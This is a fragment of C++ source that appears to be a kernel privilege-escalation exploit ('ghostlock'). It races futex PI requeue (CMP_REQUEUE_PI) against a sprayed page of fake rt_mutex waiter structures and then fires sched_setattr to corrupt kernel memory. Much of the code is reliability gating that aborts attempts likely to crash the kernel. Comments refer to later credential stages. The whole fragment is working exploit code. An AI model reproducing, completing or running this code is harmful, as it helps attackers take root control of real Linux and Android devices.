                     * do not have. Records the rb_leftmost word we are about to
                     * arm over + whether it is 0 (the pass6.7 empty-cache
                     * expectation), the canary verdict, and the divergence
                     * count. Buffered here (pure memory) and flushed after the
                     * critical section. rb_leftmost==0 + canary=ok is the
                     * healthy signature; non-zero on a canary-OK page is the
                     * dangle/foreign signal to catch BEFORE the walk. */
                    char pageline[256];
                    pageline[0] = 0;
                    {
                        bool rb_valid = false;
                        std::uint64_t rb_leftmost = 0;
                        const unsigned char *pb0 =
                                session::g_exploit_session.heap.skb_buffer.get();
                        if (pb0 != nullptr) {
                            rb_leftmost = memory::rt_mutex_plant_rb_leftmost(
                                    {reinterpret_cast<const std::byte *>(pb0),
                                     attack::kPayloadChunkSize},
                                    plant_spec, &rb_valid);
                        }
                        const char *canary =
                                plant_chk.ok
                                        ? "ok"
                                        : (std::strcmp(plant_chk.field,
                                                       "canary") == 0
                                                   ? "diverged"
                                                   : "unreached");
                        (void) snprintf(
                                pageline, sizeof(pageline),
                                "PAGELIVE arm_id=%d attempt=%d "
                                "rb_leftmost=%016zx empty=%d canary=%s "
                                "check=%s diffs=%zu",
                                arm_id, seq,
                                static_cast<std::size_t>(rb_leftmost),
                                (rb_valid && rb_leftmost == 0) ? 1 : 0, canary,
                                plant_chk.field, diff_n);
                    }
                    /* pass6.9 (DIAGNOSIS14): the walk-replay pre-fire gate. Runs
                     * the SAME rt_mutex_adjust_prio_chain replay over the ACTUAL
                     * deposit bytes re-read above (the lock header + the planted
                     * sentinel node) to catch the S9 class BEFORE the fire: a
                     * node prio word that is no longer the sentinel (0xFFFFFFFF)
                     * sorts the requeue LEFTMOST -> [703]
                     * wake_up_process(init_task) -> image-indexed
                     * sched_class->enqueue_task deref (the pass6.8 panic). Pure
                     * memory (no syscall); the verdict + stamp are buffered here
                     * and flushed after the critical section. */
                    walkreplay::GateIn gin{};
                    bool walk_safe = true;
                    const char *walk_abort_field = nullptr;
                    char walkline[192];
                    walkline[0] = 0;
                    {
                        const unsigned char *pg =
                                session::g_exploit_session.heap.skb_buffer.get();
                        if (pg == nullptr) {
                            walk_safe = false;
                            walk_abort_field = "chunk";
                            (void) snprintf(
                                    walkline, sizeof(walkline),
                                    "WALKGATE arm_id=%d attempt=%d "
                                    "verdict=UNSAFE field=chunk node_prio=0",
                                    arm_id, seq);
                        } else {
                            const std::size_t lock_off =
                                    memory::rt_mutex_plant_buf_off(
                                            plant_lock, plant_sbase,
                                            plant_delta);
                            const std::size_t node_off =
                                    memory::rt_mutex_plant_buf_off(
                                            plant_node != 0
                                                    ? plant_node
                                                    : session::g_exploit_session
                                                              .heap.current.fake_w0,
                                            plant_sbase, plant_delta);
                            if (lock_off + 0x20 > attack::kPayloadChunkSize ||
                                node_off + 0x50 > attack::kPayloadChunkSize) {
                                walk_safe = false;
                                walk_abort_field = "window";
                                (void) snprintf(
                                        walkline, sizeof(walkline),
                                        "WALKGATE arm_id=%d attempt=%d "
                                        "verdict=UNSAFE field=window node_prio=0",
                                        arm_id, seq);
                            } else {
                                const auto rd = [&pg](std::size_t off) {
                                    std::uint64_t v = 0;
                                    std::memcpy(&v, pg + off, 8);
                                    return v;
                                };
                                const uintptr_t init_task =
                                        static_cast<uintptr_t>(plant_spec.task_va);
                                gin.task_va = plant_sbase + 0x40000;
                                gin.stack_waiter_va = plant_sbase + 0x80000;
                                gin.lock_va = plant_lock;
                                gin.node_va = plant_node != 0
                                                      ? plant_node
                                                      : session::g_exploit_session
                                                                .heap.current.fake_w0;
                                gin.in0_va = plant_sbase + 0x100;
                                gin.img_base = init_task &
                                               ~static_cast<uintptr_t>(0xFFF);
                                gin.img_end = gin.img_base + 0x1000;
                                /* pass8 (DIAGNOSIS20): the owned extent the
                                 * walked node's +0x38 target must land in. */
                                gin.owned_lo = plant_sbase;
                                gin.owned_hi = plant_sbase +
                                               attack::kPayloadChunkSize;
                                gin.lock_wait_lock = rd(lock_off + 0x00);
                                gin.lock_root = rd(lock_off + 0x08);
                                gin.lock_leftmost = rd(lock_off + 0x10);
                                gin.lock_owner = rd(lock_off + 0x18);
                                gin.node_pc = rd(node_off + 0x00);
                                gin.node_right = rd(node_off + 0x08);
                                gin.node_left = rd(node_off + 0x10);
                                gin.node_task = rd(node_off + 0x30);
                                gin.node_lock = rd(node_off + 0x38);
                                gin.node_prio = rd(node_off + 0x40);
                                /* The stack waiter (task->pi_blocked_on) is the
                                 * kernel-stack rt_mutex_waiter the trigger blocks
                                 * on: its wake target is init_task (image) and its
                                 * tree_entry carries the W1 relink (pc = the page
                                 * value node, left = the relink target). Modelled
                                 * inside the in0 window so the rb_erase W1 write
                                 * resolves to a known region. */
                                gin.sw_pc = gin.in0_va;
                                gin.sw_right = 0;
                                gin.sw_left = gin.in0_va + 0x10;
                                gin.sw_task = init_task;
                                gin.sw_lock = plant_lock;
                                gin.sw_prio = 140;
                                gin.task_prio = 120 + consumer_nice;
                                const walkreplay::Verdict gv =
                                        walkreplay::walk_gate(gin);
                                walk_safe = gv.safe;
                                walk_abort_field = gv.safe ? nullptr : gv.field;
                                (void) snprintf(
                                        walkline, sizeof(walkline),
                                        "WALKGATE arm_id=%d attempt=%d "
                                        "verdict=%s field=%s src=%s "
                                        "node_prio=%016llx lock_root=%016llx "
                                        "lock_owner=%016llx",
                                        arm_id, seq,
                                        gv.safe ? "SAFE" : "UNSAFE",
                                        gv.field ? gv.field : "-",
                                        gv.src ? gv.src : "-",
                                        (unsigned long long) gin.node_prio,
                                        (unsigned long long) gin.lock_root,
                                        (unsigned long long) gin.lock_owner);
                            }
                        }
                    }
                    /* pass9 (DIAGNOSIS21): the FIRE-TIME full-chain containment
                     * gate - the same walker as the eager stamp above, run over
                     * the FRESH re-read page words inside the zero-syscall
                     * critical section. Verdict + stamp are buffered here (pure
                     * memory) and flushed after it; verdict=bad vetoes the fire
                     * (skip attempt, no syscall issued, no deposit consumed)
                     * exactly like the pass-8 walk_gate veto. */
                    bool chain_safe = true;
                    const char *chain_abort_field = nullptr;
                    char chainline[256];
                    chainline[0] = 0;
                    {
                        const unsigned char *cpg =
                                session::g_exploit_session.heap.skb_buffer.get();
                        walkreplay::FullChainVerdict cv{};
                        cv.owned_lo = plant_sbase;
                        cv.owned_hi = plant_sbase + attack::kPayloadChunkSize;
                        if (cpg == nullptr) {
                            /* cv.ok=false here feeds the single shared
                             * chain_safe assignment below (one authority). */
                            chain_abort_field = "chunk";
                            cv.ok = false;
                            cv.fail.field = "chunk";
                        } else {
                            const auto crd = [&cpg, plant_sbase,
                                              plant_delta](std::uint64_t va,
                                                           std::size_t off,
                                                           std::uint64_t &out) {
                                if (va < plant_sbase ||
                                    va >= plant_sbase +
                                                 attack::kPayloadChunkSize)
                                    return false;
                                const std::size_t o =
                                        memory::rt_mutex_plant_buf_off(
                                            va, plant_sbase, plant_delta) +
                                        off;
                                if (o + sizeof(out) >
                                    attack::kPayloadChunkSize)
                                    return false;
                                std::memcpy(&out, cpg + o, sizeof(out));
                                return true;
                            };
                            cv = walkreplay::full_chain_gate(
                                    plant_lock, crd, cv.owned_lo, cv.owned_hi);
                        }
                        chain_safe = cv.ok;
                        if (!cv.ok) chain_abort_field = cv.fail.field;
                        walkreplay::full_chain_stamp_line(
                                chainline, sizeof(chainline), "sched_setattr",
                                cv, cv.owned_lo, cv.owned_hi);
                    }
                    long sched_ret = -1;
                    int sched_errno = 0;
                    long long t_arm = 0;
                    long long t_after = 0;
                    char trig_line[256];
                    trig_line[0] = 0;
                    if (plant_chk.ok && walk_safe && chain_safe &&
                        task_gate_ok) {
                        /* stamp (buffered) -> arm: the freshest snapshot */
                        (void) snprintf(
                                trig_line, sizeof(trig_line),
                                "[route] trigger_diag tag=sched_setattr tid=%d "
                                "nice=%d call=%d arm_id=%d wait_futex=%u "
                                "target_futex=%u chain_futex=%u "
                                "owner_chain_done=%d requeue_errno=%d "
                                "pi_blocked_on=%d elapsed_ms=%lld",
                                tid, consumer_nice,
                                race->consumer_calls.load(), arm_id,
                                race->wait_futex,
                                race->target_futex, race->chain_futex,
                                race->owner_chain_done.load(),
                                race->requeue_errno.load(),
                                race->requeue_errno.load() == EDEADLK ? 1 : 0,
                                elapsed_since_ms(race->run_start_ms.load()));
                        t_arm = support::trial_now_us();
                        sched_ret = support::sched_setattr_raw(tid, consumer_nice);
                        sched_errno = errno;
                        t_after = support::trial_now_us();
                    }
                    /* [CRITICAL-END] */
                    if (!plant_chk.ok) {
                        /* no syscall was issued: end the attempt cleanly */
                        pr_info("%s\n", pageline);
                        pr_warning("PLANT_RECYCLED arm_id=%d attempt=%d "
                                   "field=%s lock=%016zx off=%zu diffs=%zu\n",
                                   arm_id, seq,
                                   plant_chk.field, (size_t) plant_lock,
                                   plant_chk.off, diff_n);
                        /* pass6.7 (DIAGNOSIS12 §6): the full divergence list -
 * field + offset + want/got per word. One trace now separates the classes:
 * a planter/verifier disagreement is one systematic word (H2), foreign page
 * content is scattered words no plant can produce (H1). */
                        const std::size_t shown =
                                diff_n < 8 ? diff_n : static_cast<std::size_t>(8);
                        for (std::size_t di = 0; di < shown; di++) {
                            pr_warning("PLANT_DIVERGE field=%s off=%zu "
                                       "want=%016zx got=%016zx\n",
                                       diffs[di].field, diffs[di].off,
                                       (size_t) diffs[di].want,
                                       (size_t) diffs[di].got);
                        }
                        pr_warning("TRIGGER-GUARD ABORT arm_id=%d attempt=%d "
                                   "reason=plant-recycled requeue_errno=%d\n",
                                   arm_id, seq, race->requeue_errno.load());
                        race->consumer_go.store(0);
                        race->consumer_inflight.store(0);
                        break;
                    }
                    if (!walk_safe) {
                        /* pass6.9 (DIAGNOSIS14): the plant windows are intact
                         * but the walk-replay over the ACTUAL bytes is not
                         * walk-safe (the S9 class: a node prio that is no longer
                         * the sentinel sorts the requeue leftmost -> the [703]
                         * wake -> image-indexed enqueue_task deref). No syscall
                         * was issued: abort BEFORE the fire. */
                        pr_info("%s\n", pageline);
                        pr_info("%s\n", walkline);
                        pr_warning("TRIGGER-GUARD ABORT arm_id=%d attempt=%d "
                                   "reason=walk-replay-unsafe:%s "
                                   "requeue_errno=%d\n",
                                   arm_id, seq,
                                   walk_abort_field ? walk_abort_field : "?",
                                   race->requeue_errno.load());
                        race->consumer_go.store(0);
                        race->consumer_inflight.store(0);
                        break;
                    }
                    if (!chain_safe) {
                        /* pass9 (DIAGNOSIS21): the plant windows are intact and
                         * the single-hop gate is SAFE, but the FULL-CHAIN
                         * containment walk found a link whose value no longer
                         * resolves inside the owned extent (the trial-74/75
                         * deeper-hop garbage class). No syscall was issued:
                         * abort BEFORE the fire; the deposit stays unconsumed
                         * for the backend retry's fresh re-spray. */
                        pr_info("%s\n", pageline);
                        pr_info("%s\n", walkline);
                        pr_info("%s\n", chainline);
                        pr_warning("TRIGGER-GUARD ABORT arm_id=%d attempt=%d "
                                   "reason=chain-gate:%s "
                                   "requeue_errno=%d\n",
                                   arm_id, seq,
                                   chain_abort_field ? chain_abort_field : "?",
                                   race->requeue_errno.load());
                        race->consumer_go.store(0);
                        race->consumer_inflight.store(0);
                        break;
                    }
                    if (!task_gate_ok) {
                        /* pass10 (DIAGNOSIS22): the page-side gates are all
                         * SAFE, but a TASK-SIDE pi word failed containment
                         * (once kTaskSideReaderAvailable flips: a live
                         * kernel-heap waiter/class garbage in the victim's or
                         * the churn task's pi_blocked_on/pi_waiters - the
                         * trial-74/76 fault-carrier class). No syscall was
                         * issued: abort BEFORE the fire; the deposit stays
                         * unconsumed for the backend retry's fresh re-spray. */
                        pr_info("%s\n", pageline);
                        pr_info("%s\n", walkline);
                        pr_info("%s\n", chainline);
                        pr_warning("TRIGGER-GUARD ABORT arm_id=%d attempt=%d "
                                   "reason=task-gate:%s "
                                   "requeue_errno=%d\n",
                                   arm_id, seq,
                                   task_gate_field ? task_gate_field : "?",
                                   race->requeue_errno.load());
                        race->consumer_go.store(0);
                        race->consumer_inflight.store(0);
                        break;
                    }
                    /* flush the buffered stamps (page-liveness + walk-gate +
                     * full-chain gate + trigger), then the uniform audit and the
                     * measured deltas (deposit -> re-read -> arm). The SYSPOST
                     * is the process-survived-the-syscall outcome (Part 2.4);
                     * the W1 verify that follows carries the same arm_id
                     * (Part 2.4). */
                    pr_info("%s\n", pageline);
                    pr_info("%s\n", walkline);
                    pr_info("%s\n", chainline);
                    pr_info("%s\n", trig_line);
                    pr_info("SYSPOST tag=sched_setattr arm_id=%d attempt=%d "
                            "ret=%ld errno=%d t=%lldus\n",
                            arm_id, seq, sched_ret, sched_errno, t_after);
                    pr_info("ARM_TIMING arm_id=%d deposit_to_reread_us=%lld "
                            "reread_to_arm_us=%lld trigger_us=%lld\n",
                            arm_id,
                            t_reread - race->armed_deposit_us.load(),
                            t_arm - t_reread, t_after - t_arm);
                    if (sched_ret != 0) {
                        pr_error("sched_setattr(%d,BATCH,nice=%d) ret=%ld "
                                 "errno=%d\n",
                                 tid, consumer_nice, sched_ret, sched_errno);
                    }
                    if (sched_ret == 0) race->consumer_success.fetch_add(1);
                    race->consumer_inflight.store(0);
                    calls_this_seq++;
                    /* pass6.7 (DIAGNOSIS12 §5): one armed walk per slot. A
                     * successful sched_setattr is the prio change - the walk
                     * ran and consumed the W1 shape; further calls are pure
                     * exposure with no write left to deliver (the tightest
                     * possible arm window). A failed call never entered the
                     * prio-change path, so it is not a walk and the burst may
                     * retry it within the existing max_calls bound. */
                    if (sched_ret == 0) {
                        race->consumer_go.store(0);
                        break;
                    }
                    if (static_cast<uint32_t>(calls_this_seq) >=
                        session::g_exploit_session.profile.select_consumer_max_calls()) {
                        race->consumer_go.store(0);
                        break;
                    }
                }
            }
        }
        support::trial_thread_event("consumer", "exit");
        return nullptr;
    }

    void reset_main_route_state(void) {
        int32_t fast_repair = session::g_exploit_session.race.fast_repair.load();
        if (!session::g_exploit_session.race.reset(
            fast_repair ? 5000 : session::g_exploit_session.profile.select_enter_delay_us(),
            config::runtime_config_snapshot().main_cpu,
            config::runtime_config_snapshot().consumer_cpu)) {
            support::fail_stop_dirty_race("reset with live PI workers", EBUSY);
        }
        session::g_exploit_session.race.fast_repair.store(fast_repair);
        /* pass12 (PR#960 fix 1): reject profile orderings where the chain
         * deadline cannot sit between the requeue settle and the waiter
         * timeout, before any worker starts. */
        if (chain_timeout_us() == 0) {
            support::fail_stop_dirty_race(
                "chain timeout must sit between the requeue settle and the waiter timeout",
                EINVAL);
        }
    }
} // namespace ghostlock::race

/* Wait for the parked waiter/owner pair, trigger the PI requeue and return the
 * route outcome once the waiter reported completion. The count/timeout policy
 * lives in outcome_with_counters(); the route_done wait is bounded by the
 * profile's race_route_done_timeout_ms (default 12 s) and maps a timeout to
 * ROUTE_DIRTY_FAILURE. */
ghostlock::route::RouteStatus ghostlock::race::PiRace::run() noexcept {
    run_start_ms.store(now_mono_ms());
    while (!waiter_waiting.load() || !owner_started.load())
        usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
    pr_info("[route] waiter parked; owner started\n");
    /* pass12 (PR#960 fix 1): wait until the owner is actually sleeping in
     * FUTEX_LOCK_PI on the chain futex before requeueing, so the PI cycle
     * owner->chain->waiter exists when the requeue runs and the requeue
     * returns -EDEADLK. A pre-syscall flag is not enough: the owner can be
     * descheduled before it enters the kernel. */
    if (!wait_for_owner_chain_queue(*this)) {
        pr_warning("[route] owner did not queue on chain before deadline\n");
        return route::RouteStatus{
            .code = route::ROUTE_DIRTY_FAILURE,
            .step = 22,
            .error_number = ETIMEDOUT,
        };
    }
    usleep(route_settle_us());
    if (owner_chain_done.load() || owner_stop.load()) {
        pr_warning("[route] owner left the chain before requeue\n");
        return route::RouteStatus{
            .code = route::ROUTE_DIRTY_FAILURE,
            .step = 22,
            .error_number = ETIMEDOUT,
        };
    }
    /* pass7.0 (DIAGNOSIS15): the PRE-REQUEUE walk gate. gl68/gl69 proved the
     * pass6.9 consumer gate runs too late for the arm decision: CMP_REQUEUE_PI
     * enters the kernel ~948 ms BEFORE the deposit lands (gl69: FUTEXOP enter
     * t=7122739319 -> deposit_begin t=7123687089; 947-951 ms in all four
     * trials), so a verdict computed after the deposit cannot protect the
     * requeue, and the buffer-only view mirrors the plant image instead of the
     * kernel page (DIAGNOSIS14 §5: no kernel-read primitive exists). This gate
     * reads the CURRENT (pre-deposit) bytes at the armed/legacy lock+node
     * identity from the deposit page image - the same buffer read the deposit
     * plant-check and the consumer gate use - replays them through
     * walkreplay::walk_gate and VETOES the arm on UNSAFE: NO CMP_REQUEUE_PI is
     * issued, the attempt returns Retryable and the backend retry re-sprays a
     * fresh page. Runs OUTSIDE the consumer's critical region (which stays
     * I/O-free); this is main-thread setup before the dangerous syscall. */
    {
        const unsigned char *pg =
                session::g_exploit_session.heap.skb_buffer.get();
        const uintptr_t gate_sbase =
                session::g_exploit_session.heap.current.base;
        const long long gate_delta =
                static_cast<long long>(
                        session::g_exploit_session.heap.current.fake_w0 -
                        gate_sbase) -
                static_cast<long long>(kernel::W0_OFF);
        /* The deposit stashes this attempt's slot AFTER the requeue (waiter
         * thread, arm time), so pre-deposit the armed fields read as zero
         * (reset per route); fall back to the legacy fixed pair exactly like
         * the consumer gate does. */
        const uintptr_t gate_lock_armed = armed_lock_slot.load();
        const uintptr_t gate_node_armed = armed_lock_node.load();
        const uintptr_t gate_lock = gate_lock_armed != 0
                                            ? gate_lock_armed
                                            : session::g_exploit_session.heap
                                                      .current.fake_lock;
        const uintptr_t gate_node = gate_node_armed != 0
                                            ? gate_node_armed
                                            : session::g_exploit_session.heap
                                                      .current.fake_w0;
        walkreplay::GateIn gin{};
        bool gate_safe = true;
        const char *gate_field = nullptr;
        char gateline[192];
        if (pg == nullptr) {
            gate_safe = false;
            gate_field = "chunk";
            (void) snprintf(
                    gateline, sizeof(gateline),
                    "WALKGATE arm_id=%d verdict=UNSAFE field=chunk why=- "
                    "src=predeposit node_prio=0",
                    arm_id.load());
        } else {
            const std::size_t lock_off = memory::rt_mutex_plant_buf_off(
                    gate_lock, gate_sbase, gate_delta);
            const std::size_t node_off = memory::rt_mutex_plant_buf_off(
                    gate_node, gate_sbase, gate_delta);
            if (lock_off + memory::kRtMutexHeaderBytes >
                            attack::kPayloadChunkSize ||
                node_off + memory::kRtMutexWaiterNodeBytes >
                        attack::kPayloadChunkSize) {
                gate_safe = false;
                gate_field = "window";
                (void) snprintf(
                        gateline, sizeof(gateline),
                        "WALKGATE arm_id=%d verdict=UNSAFE field=window why=- "
                        "src=predeposit node_prio=0",
                        arm_id.load());
            } else {
                const auto rd = [&pg](std::size_t off) {
                    std::uint64_t v = 0;
                    std::memcpy(&v, pg + off, 8);
                    return v;
                };
                const uintptr_t init_task =
                        static_cast<uintptr_t>(profile::slide_init_task());
                gin.task_va = gate_sbase + 0x40000;
                gin.stack_waiter_va = gate_sbase + 0x80000;
                gin.lock_va = gate_lock;
                gin.node_va = gate_node;
                gin.in0_va = gate_sbase + 0x100;
                gin.img_base = init_task & ~static_cast<uintptr_t>(0xFFF);
                gin.img_end = gin.img_base + 0x1000;
                /* pass8 (DIAGNOSIS20): the owned extent the walked node's
                 * +0x38 target must land in. */
                gin.owned_lo = gate_sbase;
                gin.owned_hi = gate_sbase + attack::kPayloadChunkSize;
                gin.lock_wait_lock = rd(lock_off + 0x00);
                gin.lock_root = rd(lock_off + 0x08);
                gin.lock_leftmost = rd(lock_off + 0x10);
                gin.lock_owner = rd(lock_off + 0x18);
                gin.node_pc = rd(node_off + 0x00);
                gin.node_right = rd(node_off + 0x08);
                gin.node_left = rd(node_off + 0x10);
                gin.node_task = rd(node_off + 0x30);
                gin.node_lock = rd(node_off + 0x38);
                gin.node_prio = rd(node_off + 0x40);
                /* Same stack-waiter model as the consumer gate: the trigger
                 * blocks on the kernel-stack waiter whose wake target is
                 * init_task (image). */
                gin.sw_pc = gin.in0_va;
                gin.sw_right = 0;
                gin.sw_left = gin.in0_va + 0x10;
                gin.sw_task = init_task;
                gin.sw_lock = gate_lock;
                gin.sw_prio = 140;
                gin.task_prio = 120 + kernel::PSELECT_CONSUMER_NICE;
                const walkreplay::Verdict gv = walkreplay::walk_gate(gin);
                /* pass7.1/pass7.2 (DIAGNOSIS16/17): the baseline-vs-hot rule.
                 * Pre-deposit the armed fields read zero, so the identity falls
                 * back to the legacy W0 waiter whose +0x40 prio word the spray
                 * builder stamps with kernel::FAKE_WAITER_PRIO (140) - the
                 * pass7.0 sentinel contract was unsatisfiable AT THIS SITE (the
                 * deposit plants 0xFFFFFFFF only after the gate ran) and vetoed
                 * every arm (trial 70). Baseline word ({sentinel, template}) =>
                 * our plant, not hot: PROCEED, downgrading the replay's WAKE
                 * CONTINUATION as a whole path - any of the four wake fields,
                 * any why (trial 71: the pass7.1 single-signature whitelist was
                 * built from the HOST-modeled shape and missed the device's
                 * kernel-range wake-target load failure at wake_task->pi_lock,
                 * 12/12 arms stalled). Any OTHER word = a live kernel node (the
                 * S9 class) => veto, fail closed; findings outside the wake
                 * closure stand and veto with their own field. pass11
                 * (DIAGNOSIS23) refines the downgrade to NAMED why tokens only:
                 * an UNNAMED (unknown) finding now vetoes - see the fail-closed
                 * UNNAMED-word rule in walk_replay.hpp. */
                /* Two-sided consistency: the hermetic walkreplay baseline word
                 * must stay the spray builder's stamp. */
                static_assert(walkreplay::kPredepositTemplatePrio ==
                              static_cast<std::uint64_t>(
                                      kernel::FAKE_WAITER_PRIO));
                const bool gate_veto =
                        walkreplay::predeposit_prio_veto(gv, gin.node_prio);
                /* pass11 (DIAGNOSIS23): the unknown-word veto case - a baseline
                 * prio word plus a wake-closure finding the model could NOT
                 * name (why=unknown/null/unrecognized). Trial 76's fired attempt
                 * proceeded exactly here and died inside sched_setattr. The
                 * skip mechanic is IDENTICAL to UNSAFE (gate_safe=false feeds
                 * the ABORT chain below: attempt skipped, no CMP_REQUEUE_PI,
                 * deposit unconsumed, ROUTE_RETRYABLE step 22); only the stamp
                 * differs: verdict=VETO and why=unknown-<word:016x> carry the
                 * unrecognized word, so the next trial prints the exact pointer
                 * the kernel would later fault around. */
                const bool unknown_veto =
                        gate_veto && walkreplay::predeposit_unknown_veto(
                                             gv, gin.node_prio);
                /* pass7.2 glue fix: the RULE is the decision. pass7.1 kept
                 * gate_safe = gv.safe and only forced it false inside the veto
                 * branch, so a DOWNGRADED (proceeding) baseline arm still hit
                 * the ABORT below - the downgrade was dead at the glue level
                 * (trials 70/71 never exercised it: both vetoed earlier). */
                /* pass12b: advisory - stamp only, never veto (see kWalkGateAdvisory). */
                gate_safe = walkreplay::kWalkGateAdvisory ? true : !gate_veto;
                if (gate_veto) {
                    gate_field = walkreplay::predeposit_prio_baseline(
                                        gin.node_prio)
                                    ? gv.field        /* baseline: replay field */
                                    : "node->prio";   /* hot: fail closed */
                } else {
                    /* Proceed: a clean plant shows no field; a downgraded wake
                     * finding keeps its field+why for trace diagnostics. */
                    gate_field = gv.safe ? nullptr : gv.field;
                }
                /* Stamp why-token: NAMED findings keep their bare why (every
                 * non-unknown path stays bit-identical); the unknown-veto
                 * stamps the observed word per the pass11 grammar. */
                char unknown_why[32];
                const char *why_tok = gv.why ? gv.why : "-";
                if (unknown_veto) {
                    (void) snprintf(
                            unknown_why, sizeof(unknown_why), "unknown-%016llx",
                            (unsigned long long)
                                    walkreplay::unknown_stamp_word(gv));
                    why_tok = unknown_why;
                }
                (void) snprintf(
                        gateline, sizeof(gateline),
                        "WALKGATE arm_id=%d verdict=%s field=%s why=%s "
                        "src=predeposit node_prio=%016llx lock_root=%016llx "
                        "lock_owner=%016llx",
                        arm_id.load(),
                        unknown_veto ? "VETO"
                                     : (gate_safe ? "SAFE" : "UNSAFE"),
                        gate_field ? gate_field : "-",
                        why_tok,
                        (unsigned long long) gin.node_prio,
                        (unsigned long long) gin.lock_root,
                        (unsigned long long) gin.lock_owner);
            }
        }
        /* Eager + durable (stdout + logcat + fsynced trace fd + O_SYNC trial
         * log): the verdict must survive even if the process dies before the
         * next buffered line. arm_id is the monotonic per-run counter; this
         * line precedes the arm it guards (the consumer's post-deposit
         * WALKGATE carries arm_id+1 until another veto intervenes). */
        pr_info("%s\n", gateline);
        /* pass8 (DIAGNOSIS20): the eager +0x38 readability stamp for the
         * REQUEUE walk entry - the gated identity's node +0x38 word (already
         * read into gin.node_lock above; zero when the window was not
         * representable, which fails closed) + the owned extent, durable
         * before CMP_REQUEUE_PI fires (same arm-time flush contract as the
         * gate line). */
        {
            const walkreplay::Plus38Readability d20_r =
                    walkreplay::plus38_readability(
                            gin.node_lock, gate_sbase,
                            gate_sbase + attack::kPayloadChunkSize);
            char d20line[256];
            (void) snprintf(
                    d20line, sizeof(d20line),
                    "DIAGNOSIS20 entry=requeue arm_id=%d node=%016llx "
                    "plus38=%016llx owned=[%016llx,%016llx) verdict=%s",
                    arm_id.load(),
                    (unsigned long long) gate_node,
                    (unsigned long long) gin.node_lock,
                    (unsigned long long) gate_sbase,
                    (unsigned long long) gate_sbase +
                        (unsigned long long) attack::kPayloadChunkSize,
                    d20_r.ok ? "ok" : "unreadable");
            pr_info("%s\n", d20line);
        }
        /* pass9 (DIAGNOSIS21): the eager FULL-CHAIN containment stamp for the
         * REQUEUE walk entry - same walker + vocabulary as the consumer site
         * (walk_replay.hpp full_chain_gate), run over the CURRENT page bytes at
         * the gated lock identity, durable before CMP_REQUEUE_PI fires (same
         * arm-time flush contract as the WALKGATE/DIAGNOSIS20 lines above; this
         * site runs OUTSIDE the consumer's critical region). verdict=bad vetoes
         * the arm below: no CMP_REQUEUE_PI is issued, the attempt returns
         * Retryable and the backend retry re-sprays a fresh page. */
        bool chain_safe = true;
        const char *chain_field = nullptr;
        /* pass10 (DIAGNOSIS22): task-side containment verdict for the REQUEUE
         * entry - same seam as the consumer site (walk_replay.hpp pass-10
         * layer); evaluated here (outside any critical region) and joined to
         * the arm veto below. Dormant while kTaskSideReaderAvailable==false. */
        bool task_ok = true;
        const char *task_field = nullptr;
        char chainline[256];
        chainline[0] = 0;
        {
            walkreplay::FullChainVerdict cv{};
            cv.owned_lo = gate_sbase;
            cv.owned_hi = gate_sbase + attack::kPayloadChunkSize;
            if (pg == nullptr) {
                /* cv.ok=false here feeds the single shared chain_safe
                 * assignment below (one authority). */
                chain_field = "chunk";
                cv.ok = false;
                cv.fail.field = "chunk";
            } else {
                const auto crd = [&pg, gate_sbase, gate_delta](
                        std::uint64_t va, std::size_t off,
                        std::uint64_t &out) {
                    /* Range-check BEFORE the mask-based offset map: a foreign
                     * VA must fail closed, not alias onto our page bytes. */
                    if (va < gate_sbase ||
                        va >= gate_sbase + attack::kPayloadChunkSize)
                        return false;
                    const std::size_t o =
                            memory::rt_mutex_plant_buf_off(
                                va, gate_sbase, gate_delta) +
                            off;
                    if (o + sizeof(out) > attack::kPayloadChunkSize)
                        return false;
                    std::memcpy(&out, pg + o, sizeof(out));
                    return true;
                };
                cv = walkreplay::full_chain_gate(gate_lock, crd, cv.owned_lo,
                                                 cv.owned_hi);
            }
            chain_safe = cv.ok;
            if (!cv.ok) chain_field = cv.fail.field;
            /* pass10 (DIAGNOSIS22): the WAKETASK victim subject set over the
             * gated extent; churn identity absent (no pre-fire source =>
             * skipped). Profile-driven offsets, same authorities as the
             * consumer site. */
            const walkreplay::TaskSideVerdict c_ts =
                    walkreplay::evaluate_task_side(
                            static_cast<std::uintptr_t>(
                                    ghostlock::profile::slide_init_task()),
                            0, cv.owned_lo, cv.owned_hi,
                            walkreplay::TaskSideOffsets{
                                    ghostlock::profile::fake_task_pi_lock_off(),
                                    ghostlock::profile::fake_task_pi_waiters_off(),
                                    ghostlock::profile::fake_task_pi_blocked_on_off()});
            if (c_ts.verified && !c_ts.ok) {
                task_ok = false;
                task_field = c_ts.fail.field;
            }
            walkreplay::full_chain_stamp_line(chainline, sizeof(chainline),
                                              "requeue", cv, cv.owned_lo,
                                              cv.owned_hi, &c_ts);
            pr_info("%s\n", chainline);
        }
        if (!gate_safe || !chain_safe || !task_ok) {
            if (!gate_safe) {
                pr_warning("TRIGGER-GUARD ABORT arm_id=%d "
                           "reason=walk-replay-unsafe:%s src=predeposit "
                           "requeue_skipped=1\n",
                           arm_id.load(), gate_field ? gate_field : "?");
                support::trial_stage("predeposit_walkgate_veto");
            } else if (!chain_safe) {
                /* pass9 (DIAGNOSIS21): the single-hop gate proceeded but the
                 * full-chain containment walk found a garbage link value -
                 * veto the requeue too (fail closed). */
                pr_warning("TRIGGER-GUARD ABORT arm_id=%d "
                           "reason=chain-gate:%s src=predeposit "
                           "requeue_skipped=1\n",
                           arm_id.load(), chain_field ? chain_field : "?");
                support::trial_stage("predeposit_chaingate_veto");
            } else {
                /* pass10 (DIAGNOSIS22): the page-side gates proceeded but a
                 * task-side pi word failed containment (once the reader lands)
                 * - veto the requeue too (fail closed). */
                pr_warning("TRIGGER-GUARD ABORT arm_id=%d "
                           "reason=task-gate:%s src=predeposit "
                           "requeue_skipped=1\n",
                           arm_id.load(), task_field ? task_field : "?");
                support::trial_stage("predeposit_taskgate_veto");
            }
            /* Retryable, NOT DirtyFailure: run_main_route_threads only
             * fail-stops on DIRTY_FAILURE; Retryable flows into request_stop +
             * join and the backend retry_write_stage re-arms with a fresh
             * spray/slot/requeue. step 22 is otherwise unused (19-21 are the
             * PI worker lifecycle failures, 58+ the credential stages). */
            return route::RouteStatus{
                .code = route::ROUTE_RETRYABLE,
                .step = 22,
                .error_number = EBUSY,
            };
        }
    }
    /* pass6.2: word snapshot immediately before the armed requeue (durable
     * line before the dangerous call); the call itself is audited inside
     * futex_op (FUTEXOP enter/leave). */
    support::trial_futex_snap("pre_requeue", &wait_futex, &target_futex,
                              &chain_futex);
    /* pass6.3 R3: arm the trigger guard's expected word copies at the same
     * moment as the pre_requeue FUTEXSNAP. */
